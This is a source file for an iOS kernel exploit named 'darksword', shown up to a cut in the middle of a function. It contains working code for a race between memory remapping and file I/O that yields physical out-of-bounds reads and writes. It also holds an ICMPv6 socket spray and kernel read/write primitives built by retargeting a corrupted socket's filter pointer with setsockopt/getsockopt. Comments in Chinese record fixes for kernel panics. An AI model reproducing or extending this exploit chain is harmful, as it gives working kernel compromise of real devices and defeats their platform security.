//
//  darksword.m
//  darksword
//
//  Created by ruter on 23.03.26.
//

#include "darksword.h"
#include "persistence.h"
#include "utils.h"
#include "xpaci.h"
#include "offsets.h"
#include <stdio.h>
#include <stdlib.h>
#include <stdint.h>
#include <stdbool.h>
#include <stdarg.h>
#include <string.h>
#include <strings.h>
#include <unistd.h>
#include <fcntl.h>
#include <errno.h>
#include <pthread.h>
#include <sys/file.h>
#include <sys/uio.h>
#include <sys/utsname.h>
#include <sys/sysctl.h>
#include <sys/socket.h>
#include <netinet/in.h>
#include <netinet/icmp6.h>
#include <mach/mach.h>
#include <mach/mach_error.h>
#include <mach-o/dyld.h>
#include <CoreFoundation/CoreFoundation.h>
#import <Foundation/Foundation.h>
#include <limits.h>

extern kern_return_t mach_vm_map(vm_map_t, mach_vm_address_t *, mach_vm_size_t,
    mach_vm_offset_t, int, mem_entry_name_port_t, memory_object_offset_t,
    boolean_t, vm_prot_t, vm_prot_t, vm_inherit_t);
extern kern_return_t mach_vm_allocate(vm_map_t, mach_vm_address_t *, mach_vm_size_t, int);
extern kern_return_t mach_vm_deallocate(vm_map_t, mach_vm_address_t, mach_vm_size_t);
extern int fileport_makeport(int fd, mach_port_t *port);
extern int fileport_makefd(mach_port_t port);
extern int proc_name(int pid, void *buffer, uint32_t buffersize);
extern int proc_pidpath(int pid, void *buffer, uint32_t buffersize);

#ifndef PROC_PIDPATHINFO_MAXSIZE
#define PROC_PIDPATHINFO_MAXSIZE (4 * PATH_MAX)
#endif

uint64_t grcgadgetpacia = 0;

typedef struct __IOSurface *IOSurfaceRef;
extern IOSurfaceRef IOSurfaceCreate(CFDictionaryRef properties);
extern void        *IOSurfaceGetBaseAddress(IOSurfaceRef surface);
extern void         IOSurfacePrefetchPages(IOSurfaceRef surface);

static ds_log_callback_t g_log_callback = NULL;
static ds_progress_callback_t g_progress_callback = NULL;

void ds_set_log_callback(ds_log_callback_t callback) {
    g_log_callback = callback;
}

void ds_set_progress_callback(ds_progress_callback_t callback) {
    g_progress_callback = callback;
}

static void ds_progress(double progress) {
    static double g_max_progress = 0.0;

    if (progress < 0.0) progress = 0.0;
    if (progress > 0.99) progress = 0.99;

    if (progress < g_max_progress) return;
    g_max_progress = progress;

    if (g_progress_callback) g_progress_callback(progress);
}

static void pe_log(const char *fmt, ...) __attribute__((format(printf, 1, 2)));
static int pe_log_file_fd(void) {
    static int fd = -2;
    if (fd != -2) return fd;

    fd = -1;
    @autoreleasepool {
        NSArray<NSString *> *dirs = NSSearchPathForDirectoriesInDomains(NSDocumentDirectory, NSUserDomainMask, YES);
        NSString *docs = dirs.firstObject;
        if (docs.length == 0) return fd;

        NSString *path = [docs stringByAppendingPathComponent:@"darksword.log"];
        fd = open(path.fileSystemRepresentation, O_WRONLY | O_CREAT | O_APPEND, 0644);
    }
    return fd;
}

static void pe_log_file_write(const char *message) {
    int fd = pe_log_file_fd();
    if (fd < 0) return;

    char line[1200];
    int len = snprintf(line, sizeof(line), "(ds) %s\n", message);
    if (len <= 0) return;
    if (len >= (int)sizeof(line)) len = (int)sizeof(line) - 1;
    write(fd, line, (size_t)len);
    fsync(fd);
}

static void pe_log(const char *fmt, ...) {
    char buf[1024];
    va_list ap;
    va_start(ap, fmt);
    vsnprintf(buf, sizeof(buf), fmt, ap);
    va_end(ap);
    pe_log_file_write(buf);
    if (g_log_callback) g_log_callback(buf);
    else printf("(pe) %s\n", buf);
}

#define uwrite64(a, v)  (*(volatile uint64_t *)(uintptr_t)(a) = (uint64_t)(v))
#define uread64(a)      (*(volatile uint64_t *)(uintptr_t)(a))

static void *reverse_memmem(const void *haystack, size_t haystack_len, const void *needle, size_t needle_len) {
    if (needle_len == 0) return (void *)haystack;
    if (haystack_len < needle_len) return NULL;

    const char *h = (const char *)haystack;
    const char *n = (const char *)needle;
    for (size_t i = haystack_len - needle_len + 1; i-- > 0;) {
        if (memcmp(h + i, n, needle_len) == 0) {
            return (void *)(h + i);
        }
    }
    return NULL;
}

static void cmp8_wait_for_change(volatile uint64_t *ptr, uint64_t old_val) {
    while (*ptr == old_val) ;
}

#define PAGE_SZ          0x4000ULL
#define F_NOCACHE_       48
#define EARLY_KRW_LENGTH 0x20ULL

static bool g_ds_ready = false;
// ★ v176：pe_a18 中途没拿到 wired 页时立旗。pe() 看到它就整条链返回错误，
//   不再带着未初始化的 rw_socket_pcb 去 walking → 那一步会抛
//   "set_target_kaddr got invalid kaddr 0x20"（真机日志实锤）。
static volatile int g_pe_a18_failed = 0;

static uint64_t random_marker;
static uint64_t wired_page_marker;

static uint64_t target_file_size;
static uint64_t oob_offset = 0x100;
static uint64_t oob_size   = 0xf00;
static uint64_t n_of_oob_pages = 2;

static uint64_t pc_address;
static uint64_t pc_size;
static mach_port_t pc_object;

static uint64_t free_target;
static uint64_t free_target_size;
static int write_fd;
static int read_fd;

static volatile uint64_t *free_thread_start_ptr;
static volatile uint64_t *free_target_sync_ptr;
static volatile uint64_t *free_target_size_sync_ptr;
static volatile uint64_t *target_object_sync_ptr;
static volatile uint64_t *target_object_offset_sync_ptr;
static volatile uint64_t *go_sync_ptr;
static volatile uint64_t *race_sync_ptr;

static char *executable_name;
static bool running_in_rehosted_process = false;
static bool likely_livecontainer_guest = false;
static bool livecontainer_bundle_detected = false;

#define MAX_PROCESS_MARKERS 8
#define PROCESS_MARKER_MAX_LEN 64
static char process_markers[MAX_PROCESS_MARKERS][PROCESS_MARKER_MAX_LEN];
static size_t process_marker_count = 0;
static char guest_executable_name[PROCESS_MARKER_MAX_LEN];
static char kernel_process_name[PROCESS_MARKER_MAX_LEN];
static char host_executable_name[PROCESS_MARKER_MAX_LEN];

static double g_lastprogress = 0.0;

// ★ v198：细粒度 stage 信标。上层（JFCore）把它 fsync 到 Documents/jf_stage.txt，
//   panic 之后下次启动就能读到「上次运行停在：pe:a18-alloc-114688-fail-114688」这种
//   精确到"第几页、IOSurface 失败多少个"的遗言 —— 而不是只知道"死在 51%"。
static ds_stage_callback_t g_stage_cb = NULL;
void ds_set_stage_callback(ds_stage_callback_t cb) { g_stage_cb = cb; }
static void ds_stage(const char *s) { if (g_stage_cb && s) g_stage_cb(s); }

// ★ v198：IOSurface 成功/失败计数（能不能把页钉住＝这条链能不能活）
static uint64_t g_surface_ok = 0;
static uint64_t g_surface_fail = 0;      // 定义提前到这里（下面 create_surface 里累加）
void ds_surface_stats(uint64_t *ok, uint64_t *fail) {
    if (ok) *ok = g_surface_ok;
    if (fail) *fail = g_surface_fail;
}

static inline void ds_progresssafe(double p) {
    ds_progress(p);
}

BOOL stashkrw(void) {
    NSUserDefaults *d = [NSUserDefaults standardUserDefaults];
    if ([d boolForKey:@"stashKRW"]) return YES;
    // ★ v189：只要见过 KRWPrimitive，就说明这一轮开机真的把 primitives 交给 launchd 了。
    //   旧代码只认 bool，而没人写这个 bool → 成功过也永远走"重新起爆"，
    //   同一 boot 第二次就是在脏堆上赌 → 51% 处 panic（用户看到的"又不稳了"）。
    if ([d dictionaryForKey:@"KRWPrimitive"]) return YES;
    return NO;
}

static void addprocmarker(const char *marker) {
    if (!marker || marker[0] == '\0') {
        return;
    }

    size_t len = strnlen(marker, PROCESS_MARKER_MAX_LEN - 1);
    if (len == 0) {
        return;
    }

    for (size_t i = 0; i < process_marker_count; i++) {
        if (strncmp(process_markers[i], marker, PROCESS_MARKER_MAX_LEN) == 0) {
            return;
        }
    }

    if (process_marker_count >= MAX_PROCESS_MARKERS) {
        return;
    }

    memset(process_markers[process_marker_count], 0, PROCESS_MARKER_MAX_LEN);
    memcpy(process_markers[process_marker_count], marker, len);
    process_marker_count++;
}

static void addprocmarker_variants(const char *marker) {
    addprocmarker(marker);

    size_t len = strnlen(marker ?: "", PROCESS_MARKER_MAX_LEN - 1);
    if (len > 15) {
        char truncated[16] = {0};
        memcpy(truncated, marker, 15);
        addprocmarker(truncated);
    }
}

static void initprocmarkers(void) {
    memset(guest_executable_name, 0, sizeof(guest_executable_name));
    memset(kernel_process_name, 0, sizeof(kernel_process_name));
    memset(host_executable_name, 0, sizeof(host_executable_name));
    memset(process_markers, 0, sizeof(process_markers));
    process_marker_count = 0;
    running_in_rehosted_process = false;
    likely_livecontainer_guest = false;
    livecontainer_bundle_detected = islcruntime();

    char executable_path[PROC_PIDPATHINFO_MAXSIZE] = {0};
    uint32_t length = sizeof(executable_path);
    if (_NSGetExecutablePath(executable_path, &length) != 0) {
        executable_path[0] = '\0';
    }

    const char *guest_name = executable_path[0] ? strrchr(executable_path, '/') : NULL;
    guest_name = guest_name ? guest_name + 1 : executable_path;
    if (guest_name && guest_name[0] != '\0') {
        snprintf(guest_executable_name, sizeof(guest_executable_name), "%s", guest_name);
        executable_name = guest_executable_name;
    } else {
        executable_name = NULL;
    }

    char host_executable_path[PROC_PIDPATHINFO_MAXSIZE] = {0};
    if (proc_pidpath(getpid(), host_executable_path, sizeof(host_executable_path)) > 0) {
        const char *host_name = strrchr(host_executable_path, '/');
        host_name = host_name ? host_name + 1 : host_executable_path;
        if (host_name && host_name[0] != '\0') {
            snprintf(host_executable_name, sizeof(host_executable_name), "%s", host_name);
        }
    }

    int proc_name_length = proc_name(getpid(), kernel_process_name, sizeof(kernel_process_name));
    if (proc_name_length <= 0) {
        kernel_process_name[0] = '\0';
    }

    likely_livecontainer_guest = livecontainer_bundle_detected;
    running_in_rehosted_process = likely_livecontainer_guest;

    if (running_in_rehosted_process) {
        if (likely_livecontainer_guest) {
            addprocmarker_variants("LiveProcess");
        }
        addprocmarker_variants(kernel_process_name);
        addprocmarker_variants(host_executable_name);
        addprocmarker_variants(guest_executable_name);
    } else {
        addprocmarker_variants(guest_executable_name);
        addprocmarker_variants(kernel_process_name);
    }

    pe_log("executable_path:       %s", executable_path[0] ? executable_path : "(unknown)");
    pe_log("host_executable_path:  %s", host_executable_path[0] ? host_executable_path : "(unknown)");
    pe_log("guest_executable_name: %s", guest_executable_name[0] ? guest_executable_name : "(unknown)");
    pe_log("host_executable_name:  %s", host_executable_name[0] ? host_executable_name : "(unknown)");
    pe_log("kernel_process_name:   %s", kernel_process_name[0] ? kernel_process_name : "(unknown)");
    pe_log("livecontainer_bundle:  %s", livecontainer_bundle_detected ? "yes" : "no");
    pe_log("livecontainer_guest:   %s", likely_livecontainer_guest ? "yes" : "no");
    pe_log("rehosted_process:      %s", running_in_rehosted_process ? "yes" : "no");

    for (size_t i = 0; i < process_marker_count; i++) {
        pe_log("process_marker %zu: %s", i, process_markers[i]);
    }
}

int control_socket;
int rw_socket;
static uint64_t control_socket_pcb;
static uint64_t rw_socket_pcb;

uint64_t kernel_base;

// v131：由应用层（JFCore.m）实现；没实现就是 NULL，自动跳过
extern bool jf_early_install_safe_reader(void) __attribute__((weak));
uint64_t kernel_slide;
uint64_t kernel_entry;
static uint64_t our_proc;
static uint64_t our_task;

static uint64_t highest_success_idx;
static uint64_t success_read_count;
static bool is_a18_devices;
// ★ v123 修复：free_thread 的 mach_vm_map 失败时，pc_address 上留着的是上一轮的旧映射，
//   主线程如果接着 pread/pwrite，内核就会顺着一个已经作废的 UPL 去拷页 →
//   'Unexpected fault in kernel static region' → 重启。所以这里要立个旗子。
static volatile int free_map_failed;

#define MAX_SOCKET_PORTS 32768
static mach_port_t socket_ports[MAX_SOCKET_PORTS];
static uint64_t    socket_pcb_ids[MAX_SOCKET_PORTS];
static uint64_t    socket_ports_count;

static uint8_t control_data[EARLY_KRW_LENGTH];
static uint8_t early_kwrite64_write_buf[EARLY_KRW_LENGTH];
static struct iovec iov;

#define MAX_MLOCK 200000   // ★ v217.1：pe_a18 每页一个 IOSurface，4096 装不下 131072 页，剩下的 surface 全部泄漏 → 2GB 永远 wired
static struct { uint64_t address; IOSurfaceRef surf; } mlock_dict[MAX_MLOCK];
static int mlock_dict_count;

static pthread_t free_thread_jsthread;

#define MAX_GENCNT 256
static uint64_t target_inp_gencnt_list[MAX_GENCNT];
static int target_inp_gencnt_count;

static uint8_t socket_info[0x400];

static uint64_t getsockopt_read_length = 32;
static uint8_t  getsockopt_read_data[32];

static uint8_t kwrite_length_buffer[EARLY_KRW_LENGTH];

static uint8_t *default_file_content;

static void *free_thread(void *arg) {
    cmp8_wait_for_change(free_thread_start_ptr, 0);

    uint64_t ft      = *free_target_sync_ptr;
    uint64_t ft_size = *free_target_size_sync_ptr;

    cmp8_wait_for_change(go_sync_ptr, 0);

    while (uread64((uint64_t)go_sync_ptr) != 0) {
        cmp8_wait_for_change(race_sync_ptr, 0);

        mach_port_t target_object        = (mach_port_t)*target_object_sync_ptr;
        uint64_t    target_object_offset = *target_object_offset_sync_ptr;
        if (target_object == MACH_PORT_NULL || ft == 0 || ft_size == 0) {
            uwrite64((uint64_t)race_sync_ptr, 0);
            continue;
        }

        mach_vm_address_t addr = ft;

        kern_return_t kr = mach_vm_map(
            mach_task_self(), &addr, ft_size, 0,
            VM_FLAGS_FIXED | VM_FLAGS_OVERWRITE,
            target_object, target_object_offset,
            FALSE, VM_PROT_DEFAULT, VM_PROT_DEFAULT, VM_INHERIT_NONE);

        if (kr != KERN_SUCCESS) {
            pe_log("mach_vm_map failed in free_thread! kr=%d (%s)", kr, mach_error_string(kr));
            pe_log("    free_target: 0x%llx, target_size: 0x%llx, target_object: 0x%x, target_offset: 0x%llx",
                   ft, ft_size, target_object, target_object_offset);
            free_map_failed = 1;   // ★ 映射已脏：主线程不许再对这块做 pread/pwrite
        }

        uwrite64((uint64_t)race_sync_ptr, 0);
    }
    return NULL;
}

static void create_target_file(const char *path) {
    FILE *fd = fopen(path, "w");
    if (!fd) { pe_log("fopen failed: %s", path); return; }
    fwrite(default_file_content, 1, target_file_size, fd);
    fclose(fd);
}

static void init_target_file(void) {
    char read_file_path[1024], write_file_path[1024];

    confstr(_CS_DARWIN_USER_TEMP_DIR, read_file_path, 1024);
    confstr(_CS_DARWIN_USER_TEMP_DIR, write_file_path, 1024);

    char suffix[32];
    snprintf(suffix, sizeof(suffix), "/%08x", arc4random());
    strcat(read_file_path, suffix);
    snprintf(suffix, sizeof(suffix), "/%08x", arc4random());
    strcat(write_file_path, suffix);

    create_target_file(read_file_path);
    create_target_file(write_file_path);

    read_fd  = open(read_file_path, O_RDWR);
    write_fd = open(write_file_path, O_RDWR);
    pe_log("read_fd: 0x%x", read_fd);
    pe_log("write_fd: 0x%x", write_fd);

    remove(read_file_path);
    remove(write_file_path);
    fcntl(read_fd,  F_NOCACHE_, 1);
    fcntl(write_fd, F_NOCACHE_, 1);
}

static void create_physically_contiguous_mapping(mach_port_t *port,
                                                  uint64_t *address, uint64_t size) {
    CFMutableDictionaryRef dict = CFDictionaryCreateMutable(kCFAllocatorDefault, 0,
        &kCFTypeDictionaryKeyCallBacks, &kCFTypeDictionaryValueCallBacks);
    int64_t sz = (int64_t)size;
    CFNumberRef cf_number = CFNumberCreate(kCFAllocatorDefault, kCFNumberSInt64Type, &sz);
    CFDictionarySetValue(dict, CFSTR("IOSurfaceAllocSize"), cf_number);
    CFDictionarySetValue(dict, CFSTR("IOSurfaceMemoryRegion"), CFSTR("PurpleGfxMem"));

    IOSurfaceRef surface = IOSurfaceCreate(dict);
    CFRelease(dict);
    if (!surface) { pe_log("failed to create IOSurface!"); return; }

    void *physical_mapping_address = IOSurfaceGetBaseAddress(surface);
    pe_log("physical_mapping_address: %p", physical_mapping_address);

    memory_object_size_t entry_size = size;
    mach_port_t memory_object = MACH_PORT_NULL;
    kern_return_t kr = mach_make_memory_entry_64(mach_task_self(), &entry_size,
        (mach_vm_address_t)physical_mapping_address,
        VM_PROT_DEFAULT, &memory_object, MACH_PORT_NULL);
    if (kr != KERN_SUCCESS) { pe_log("mach_make_memory_entry_64 failed!"); return; }

    mach_vm_address_t new_mapping_address = 0;
    kr = mach_vm_map(mach_task_self(), &new_mapping_address, size, 0,
        VM_FLAGS_ANYWHERE | VM_FLAGS_RANDOM_ADDR,
        memory_object, 0, FALSE, VM_PROT_DEFAULT, VM_PROT_DEFAULT, VM_INHERIT_NONE);
    if (kr != KERN_SUCCESS) { pe_log("mach_vm_map failed!"); return; }

    CFRelease(surface);
    CFRelease(cf_number);
    *port = memory_object;
    *address = (uint64_t)new_mapping_address;
}

static void initialize_physical_read_write(uint64_t contiguous_mapping_size) {
    pc_size = contiguous_mapping_size;
    create_physically_contiguous_mapping(&pc_object, &pc_address, pc_size);
    pe_log("pc_object: 0x%x", pc_object);
    pe_log("pc_address: 0x%llx", pc_address);

    for (uint64_t i = 0; i < pc_size; i += 8)
        uwrite64(pc_address + i, random_marker);

    free_target = pc_address;
    free_target_size = pc_size;
    uwrite64((uint64_t)free_target_sync_ptr, free_target);
    uwrite64((uint64_t)free_target_size_sync_ptr, free_target_size);
    uwrite64((uint64_t)free_thread_start_ptr, 1);
    uwrite64((uint64_t)go_sync_ptr, 1);
}

// ★ v174：IOSurfaceCreate 会失败（内存紧的时候尤其），失败时 PrefetchPages(NULL) 没意义。
//   更要命的是：失败的页**没有被钉住**，后面 OOB 扫到它就是踩空 → panic。
//   所以这里计数，上层看到失败就中止，绝不带着"没钉住的页"继续扫。
static IOSurfaceRef create_surface_with_address(uint64_t address, uint64_t size) {
    CFMutableDictionaryRef properties = CFDictionaryCreateMutable(kCFAllocatorDefault, 0,
        &kCFTypeDictionaryKeyCallBacks, &kCFTypeDictionaryValueCallBacks);

    int64_t addr_val = (int64_t)address;
    CFNumberRef address_number = CFNumberCreate(kCFAllocatorDefault, kCFNumberSInt64Type, &addr_val);
    CFDictionarySetValue(properties, CFSTR("IOSurfaceAddress"), address_number);

    int64_t size_val = (int64_t)size;
    CFNumberRef size_number = CFNumberCreate(kCFAllocatorDefault, kCFNumberSInt64Type, &size_val);
    CFDictionarySetValue(properties, CFSTR("IOSurfaceAllocSize"), size_number);

    IOSurfaceRef surface = IOSurfaceCreate(properties);
    if (!surface) g_surface_fail++;
    else { g_surface_ok++; IOSurfacePrefetchPages(surface); }   // ★ v198：钉住一页 +1
    CFRelease(address_number);
    CFRelease(size_number);
    CFRelease(properties);
    return surface;
}

static void surface_mlock(uint64_t address, uint64_t size) {
    IOSurfaceRef surf = create_surface_with_address(address, size);
    if (mlock_dict_count < MAX_MLOCK) {
        mlock_dict[mlock_dict_count].address = address;
        mlock_dict[mlock_dict_count].surf = surf;
        mlock_dict_count++;
    }
}

static void surface_munlock(uint64_t address, uint64_t size) {
    for (int i = 0; i < mlock_dict_count; i++) {
        if (mlock_dict[i].address == address && mlock_dict[i].surf) {
            CFRelease(mlock_dict[i].surf);
            mlock_dict[i].surf = NULL;
            return;
        }
    }
}

// ★ v217.1：释放所有 IOSurface 引用。pe_a18 每页一个 surface，
// 不释放的话 131072 页的 IOSurface 会一直把它们钉成 wired —— 
// 表现就是"起爆成功、什么功能都没开，游戏也只剩 80 帧"。
static void surface_munlock_all(void) {
    for (int i = 0; i < mlock_dict_count; i++) {
        if (mlock_dict[i].surf) {
            CFRelease(mlock_dict[i].surf);
            mlock_dict[i].surf = NULL;
        }
    }
    mlock_dict_count = 0;
}

static kern_return_t physical_oob_read_mo(mach_port_t mo, uint64_t mo_offset, uint64_t size, uint64_t offset, void *buffer) {
    // ★ 逐行对齐官方 FilzaJailedDS kexploit_opa334.m 的 physical_oob_read_mo()
    //   我们这份 fork 以前多了一条"free_thread 映射失效就跳过 pread 并直接 return 1"，
    //   在 A18 上 free_thread 抖动很频繁 → 每页都被判废 → pe_v2 永远扫不到 marker。
    //   官方就是"照写 buffer、照 pread、拿不到 marker 就继续"，没有提前退出。
    uwrite64((uint64_t)target_object_sync_ptr, (uint64_t)mo);
    uwrite64((uint64_t)target_object_offset_sync_ptr, mo_offset);

    iov.iov_base = (void *)(uintptr_t)(pc_address + 0x3f00);
    iov.iov_len  = offset + size;
    *(uint64_t *)buffer = random_marker;
    uwrite64(pc_address + 0x3f00 + offset, random_marker);

    bool read_race_succeeded = false;
    ssize_t w = 0;
    uint64_t max_try = highest_success_idx + 100;      // 官方：highestSuccessIdx + 100
    for (uint64_t try_idx = 0; try_idx < max_try; try_idx++) {
        uwrite64((uint64_t)race_sync_ptr, 1);
        w = pwritev(read_fd, &iov, 1, 0x3f00);
        cmp8_wait_for_change(race_sync_ptr, 1);

        mach_vm_address_t addr = pc_address;
        kern_return_t kr = mach_vm_map(mach_task_self(), &addr, pc_size, 0,
            VM_FLAGS_FIXED | VM_FLAGS_OVERWRITE,
            pc_object, 0, FALSE, VM_PROT_DEFAULT, VM_PROT_DEFAULT, VM_INHERIT_NONE);
        if (kr != KERN_SUCCESS) {
            uwrite64((uint64_t)target_object_sync_ptr, 0);
            return kr;
        }

        if (w == (ssize_t)-1) {
            pread(read_fd, buffer, size, 0x3f00 + offset);
            uint64_t marker = *(uint64_t *)buffer;
            if (marker != random_marker) {
                read_race_succeeded = true;
                success_read_count++;
                if (try_idx > highest_success_idx) highest_success_idx = try_idx;
                break;
            } else {
                usleep(1);
            }
        }
        if (try_idx == 500) break;                      // 官方：500 轮就停
    }

    uwrite64((uint64_t)target_object_sync_ptr, 0);
    if (!read_race_succeeded) return 1;
    return KERN_SUCCESS;
}

static void physical_oob_read_mo_with_retry(mach_port_t memory_object,
                                              uint64_t seeking_offset,
                                              uint64_t oob_sz, uint64_t oob_off,
                                              void *read_buffer)
{
    // ★ v123：原来是 while(true) 无限重试 —— 每重试一次就多赌一次内核不崩。
    //   限到 24 次，还不行就带着最后一次的数据返回（上层按"没找到标记"处理）。
    for (int i = 0; i < 48; i++) {
        kern_return_t kr = physical_oob_read_mo(memory_object, seeking_offset,
                                                 oob_sz, oob_off, read_buffer);
        if (kr == KERN_SUCCESS) return;
    }
    pe_log("⚠️ oob_read_with_retry: 24 次都没成（offset=0x%llx），本次跳过", seeking_offset);
}

static void physical_oob_write_mo(mach_port_t mo, uint64_t mo_offset,
                                   uint64_t size, uint64_t offset, void *buffer)
{
    uwrite64((uint64_t)target_object_sync_ptr, (uint64_t)mo);
    uwrite64((uint64_t)target_object_offset_sync_ptr, mo_offset);

    iov.iov_base = (void *)(uintptr_t)(pc_address + 0x3f00);
    iov.iov_len  = offset + size;
    pwrite(write_fd, buffer, size, 0x3f00 + offset);

    for (uint64_t try_idx = 0; try_idx < 20; try_idx++) {
        uwrite64((uint64_t)race_sync_ptr, 1);
        preadv(write_fd, &iov, 1, 0x3f00);
        cmp8_wait_for_change(race_sync_ptr, 1);

        if (free_map_failed) {          // ★ 官方没有这个早退：重映射后继续，不中断 20 轮
            free_map_failed = 0;
            mach_vm_address_t fixaddr2 = pc_address;
            mach_vm_map(mach_task_self(), &fixaddr2, pc_size, 0,
                        VM_FLAGS_FIXED | VM_FLAGS_OVERWRITE, pc_object, 0,
                        FALSE, VM_PROT_DEFAULT, VM_PROT_DEFAULT, VM_INHERIT_NONE);
        }

        mach_vm_address_t addr = pc_address;
        kern_return_t kr = mach_vm_map(mach_task_self(), &addr, pc_size, 0,
            VM_FLAGS_FIXED | VM_FLAGS_OVERWRITE,
            pc_object, 0, FALSE, VM_PROT_DEFAULT, VM_PROT_DEFAULT, VM_INHERIT_NONE);
        if (kr != KERN_SUCCESS) { pe_log("mach_vm_map failed (oob_write)!"); return; }
    }
    uwrite64((uint64_t)target_object_sync_ptr, 0);
}

static pthread_mutex_t krwLock = PTHREAD_MUTEX_INITIALIZER;

// the krw primitive is a pair of sockets, so a second process that inherits
// them can retarget a read we are in the middle of. whoever shares the sockets
// opens the same lock file and every kread/kwrite pair runs under it.
static int krw_xproc_lock_fd = -1;

void ds_set_xproc_lock_path(const char *path) {
    pthread_mutex_lock(&krwLock);
    if (krw_xproc_lock_fd >= 0) {
        close(krw_xproc_lock_fd);
        krw_xproc_lock_fd = -1;
    }
    if (path && path[0]) {
        int fd = open(path, O_RDWR | O_CREAT, 0644);
        if (fd >= 0) {
            fcntl(fd, F_SETFD, FD_CLOEXEC);
            krw_xproc_lock_fd = fd;
        } else {
            printf("(ds) xproc lock open failed: %s\n", strerror(errno));
        }
    }
    pthread_mutex_unlock(&krwLock);
}

static inline void krw_xproc_lock(void) {
    if (krw_xproc_lock_fd >= 0) flock(krw_xproc_lock_fd, LOCK_EX);
}

static inline void krw_xproc_unlock(void) {
    if (krw_xproc_lock_fd >= 0) flock(krw_xproc_lock_fd, LOCK_UN);
}

static void set_target_kaddr(uint64_t where) {
    if(!ds_isvalid(where)) {
        printf("(ds) kaddr isn't valid: 0x%llx\n", where);

        krw_xproc_unlock();
        pthread_mutex_unlock(&krwLock);
        @throw [NSException exceptionWithName:@"dsexception"
                                       reason:[NSString stringWithFormat:@"set_target_kaddr got invalid kaddr 0x%llx", where]
                                        userInfo:nil];
    }
    memset(control_data, 0, EARLY_KRW_LENGTH);
    *(uint64_t *)control_data = where;
    int res = setsockopt(control_socket, IPPROTO_ICMPV6, ICMP6_FILTER,
                          control_data, (socklen_t)EARLY_KRW_LENGTH);
    if (res != 0) {
        pe_log("setsockopt failed (set_target_kaddr)!");
        krw_xproc_unlock();
        pthread_mutex_unlock(&krwLock);
        @throw [NSException exceptionWithName:@"dsexception"
                                        reason:@"setsockopt failed (set_target_kaddr)"
                                        userInfo:nil];
    }
}

static void early_kread(uint64_t where, void *read_buf, uint64_t size) {
    pthread_mutex_lock(&krwLock);
    if (size > EARLY_KRW_LENGTH) {
        pe_log("error: size > EARLY_KRW_LENGTH");
        pthread_mutex_unlock(&krwLock);
        return;
    }
    krw_xproc_lock();
    set_target_kaddr(where);
    socklen_t read_data_length = (socklen_t)size;
    int res = getsockopt(rw_socket, IPPROTO_ICMPV6, ICMP6_FILTER, read_buf, &read_data_length);
    if (res != 0) {
        // ★ 诊断：把 fd 和 errno 打出来 —— "getsockopt failed" 到底是 EBADF（fd 失效）
        // 还是 EINVAL/ENOENT（pcb 指向错了），两者修法完全不同。
        pe_log("getsockopt failed (early_kread)! fd=%d errno=%d(%s) size=%llu where=0x%llx",
               rw_socket, errno, strerror(errno), (unsigned long long)size,
               (unsigned long long)where);
    }
    krw_xproc_unlock();
    pthread_mutex_unlock(&krwLock);
}

static uint64_t early_kread64(uint64_t where) {
    uint64_t value = 0;
    early_kread(where, &value, 8);
    return value;
}

static void early_kwrite32bytes(uint64_t where, void *write_buf) {
    pthread_mutex_lock(&krwLock);
    krw_xproc_lock();
    set_target_kaddr(where);
    int res = setsockopt(rw_socket, IPPROTO_ICMPV6, ICMP6_FILTER,
                          write_buf, (socklen_t)EARLY_KRW_LENGTH);
    if (res != 0) { pe_log("setsockopt failed (early_kwrite32bytes)!"); }
    krw_xproc_unlock();
    pthread_mutex_unlock(&krwLock);
}

static void early_kwrite64(uint64_t where, uint64_t what) {
    // hold the lock across the full RMW so a concurrent reader/writer (or a
    // spawned helper sharing the sockets) cannot retarget mid-update.
    uint8_t buf[EARLY_KRW_LENGTH];
    pthread_mutex_lock(&krwLock);
    krw_xproc_lock();
    set_target_kaddr(where);
    socklen_t read_data_length = (socklen_t)EARLY_KRW_LENGTH;
    int res = getsockopt(rw_socket, IPPROTO_ICMPV6, ICMP6_FILTER, buf, &read_data_length);
    if (res != 0) { pe_log("getsockopt failed (early_kwrite64 read)!"); }
    *(uint64_t *)buf = what;
    res = setsockopt(rw_socket, IPPROTO_ICMPV6, ICMP6_FILTER, buf, (socklen_t)EARLY_KRW_LENGTH);
    if (res != 0) { pe_log("setsockopt failed (early_kwrite64 write)!"); }
    krw_xproc_unlock();
    pthread_mutex_unlock(&krwLock);
}

static void kread_length(uint64_t address, void *buffer, uint64_t size) {
    uint64_t remaining = size, read_offset = 0, read_size = 0;
    while (remaining != 0) {
        read_size = (remaining >= EARLY_KRW_LENGTH) ? EARLY_KRW_LENGTH : remaining;
        early_kread(address + read_offset, (uint8_t *)buffer + read_offset, read_size);
        remaining -= read_size;
        read_offset += read_size;
    }
}

static void kwrite_length(uint64_t dst, void *src, uint64_t size) {
    uint64_t remaining = size, write_offset = 0, write_size = 0;
    while (remaining != 0) {
        write_size = (remaining >= EARLY_KRW_LENGTH) ? EARLY_KRW_LENGTH : remaining;
        uint64_t kwrite_dst_addr = dst + write_offset;
        uint8_t *kwrite_src_addr = (uint8_t *)src + write_offset;
        if (write_size != EARLY_KRW_LENGTH)
            kread_length(kwrite_dst_addr, kwrite_length_buffer, EARLY_KRW_LENGTH);
        memcpy(kwrite_length_buffer, kwrite_src_addr, write_size);
        early_kwrite32bytes(kwrite_dst_addr, kwrite_length_buffer);
        remaining -= write_size;
        write_offset += write_size;
    }
}

// ★ v199：喷 socket 这条路以前**完全不可见** —— 三个系统调用都不看返回值。
//   任何一个失败（沙盒/entitlement 最容易踩），我们就是在"空喷"：
//   页被 deallocate 了、却没有任何 socket 落上去，find_and_corrupt_socket 永远不中，
//   然后继续拿那块已经还给内核的物理页做 OOB 读写 → 迟早 panic。
//   现在每个失败都计数，上层判断"喷了等于没喷"时停手（不写内核、不重启）。
static uint64_t g_spray_fd_fail = 0;
static uint64_t g_spray_port_fail = 0;
static uint64_t g_spray_info_fail = 0;
static uint64_t g_spray_gencnt_zero = 0;
static uint64_t g_spray_ok = 0;

void ds_spray_stats(uint64_t *ok, uint64_t *fdFail, uint64_t *portFail,
                    uint64_t *infoFail, uint64_t *gencntZero) {
    if (ok) *ok = g_spray_ok;
    if (fdFail) *fdFail = g_spray_fd_fail;
    if (portFail) *portFail = g_spray_port_fail;
    if (infoFail) *infoFail = g_spray_info_fail;
    if (gencntZero) *gencntZero = g_spray_gencnt_zero;
}

static mach_port_t spray_socket(void) {
    pthread_set_qos_class_self_np(QOS_CLASS_BACKGROUND, 0);
    int fd = socket(AF_INET6, SOCK_DGRAM, IPPROTO_ICMPV6);
    pthread_set_qos_class_self_np(QOS_CLASS_USER_INITIATED, 0);
    if (fd == -1) { g_spray_fd_fail++; return (mach_port_t)-1; }
